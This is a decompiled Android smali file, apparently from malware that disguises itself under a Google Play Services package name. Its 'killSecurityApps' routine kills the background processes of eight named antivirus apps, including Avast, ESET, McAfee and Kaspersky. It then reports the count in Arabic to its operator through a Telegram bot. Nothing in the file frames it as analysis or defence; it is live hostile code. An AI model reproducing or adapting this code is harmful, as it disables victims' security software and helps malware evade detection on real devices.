.class Lcom/google/android/gms/services/Features$16;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->killSecurityApps()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 1272
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 6

    .prologue
    const/4 v3, 0x0

    .line 1275
    const/16 v0, 0x8

    new-array v4, v0, [Ljava/lang/String;

    const-string v0, "com.kms.free"

    aput-object v0, v4, v3

    const/4 v0, 0x1

    const-string v1, "com.avast.android"

    aput-object v1, v4, v0

    const/4 v0, 0x2

    const-string v1, "com.eset.ems2"

    aput-object v1, v4, v0

    const/4 v0, 0x3

    const-string v1, "com.symantec.mobilesecurity"

    aput-object v1, v4, v0

    const/4 v0, 0x4

    const-string v1, "com.avg.mobileprotection"

    aput-object v1, v4, v0

    const/4 v0, 0x5

    const-string v1, "com.bitdefender.security"

    aput-object v1, v4, v0

    const/4 v0, 0x6

    const-string v1, "com.mcafee.security"

    aput-object v1, v4, v0

    const/4 v0, 0x7

    const-string v1, "com.kaspersky.secure"

    aput-object v1, v4, v0

    .line 1276
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "activity"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/ActivityManager;

    .line 1278
    array-length v5, v4

    move v2, v3

    move v1, v3

    :goto_0
    if-lt v2, v5, :cond_0

    .line 1284
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udee1\ufe0f\ud83d\udd25 *[ \u0642\u0627\u062a\u0644 \u0627\u0644\u062d\u0645\u0627\u064a\u0629 ]* \u062a\u0645 \u062a\u0639\u0637\u064a\u0644 "

    invoke-direct {v0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u062a\u0637\u0628\u064a\u0642 \u062d\u0645\u0627\u064a\u0629"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1285
    return-void

    .line 1278
    :cond_0
    aget-object v3, v4, v2

    .line 1280
    :try_start_0
    invoke-virtual {v0, v3}, Landroid/app/ActivityManager;->killBackgroundProcesses(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 1281
    add-int/lit8 v1, v1, 0x1

    .line 1278
    :goto_1
    add-int/lit8 v2, v2, 0x1

    goto :goto_0

    :catch_0
    move-exception v3

    goto :goto_1
.end method
